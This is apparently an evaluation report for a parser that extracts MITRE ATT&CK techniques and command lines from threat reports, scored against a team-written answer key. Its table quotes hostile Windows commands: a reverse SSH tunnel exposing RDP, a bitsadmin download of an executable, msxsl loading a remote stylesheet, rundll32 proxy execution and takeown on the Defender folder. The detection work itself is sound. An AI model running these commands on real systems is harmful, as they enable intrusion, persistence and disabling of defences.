# Report extraction against the answer key

Date: 2026-12-12. Key: data\report_answer_key_holdout (written by the team, development use).
Extractor: reports/report_parser.extract_all (program name matching from FYP-I, per passage, plus ATT&CK ids).

- Techniques: 8 of 8 found (recall 100%), 2 false positives (precision 80%).
- Command lines: 8 of 8 contain the expected text.

| Report | Technique | Expected | Found | Method | Command hit | Command |
|---|---|---|---|---|---|---|
| h01_sniffing.txt | T1040 | yes | True | program | True | `"C:\Program Files\Wireshark\tshark.exe" -i 3 -w C:\Users\Public\c.pcapng` |
| h01_sniffing.txt | T1113 | yes | True | program | True | `C:\Windows\System32\psr.exe /start /gui 0 /output C:\Users\Public\s.zip` |
| h02_benign_mentions.txt | T1105 | no | True | program |  | `certutil -hashfile setup.exe SHA256` |
| h02_benign_mentions.txt | T1615 | no | True | program |  | `gpresult /r` |
| h03_tunnel.html | T1572 | yes | True | program | True | `ssh.exe -N -R 13389:127.0.0.1:3389 tunnel@192.0.2.44 Later the host` |
| h03_tunnel.html | T1529 | yes | True | program | True | `shutdown /r /f /t 0` |
| h04_proxy_exec.txt | T1218.011 | yes | True | program | True | `rundll32.exe C:\Users\victim\AppData\Local\Temp\kbd.sys,DllMain` |
| h04_proxy_exec.txt | T1220 | yes | True | program | True | `msxsl.exe C:\Users\Public\cfg.xml https://static.cdn-update.com/t.xsl` |
| h05_bits_takeown.txt | T1197 | yes | True | program | True | `bitsadmin /transfer upd /priority foreground http://192.0.2.80/u.dat C:\Users\Public\u.exe` |
| h05_bits_takeown.txt | T1222.001 | yes | True | program | True | `takeown /f "C:\ProgramData\Microsoft\Windows Defender" /r /d y` |
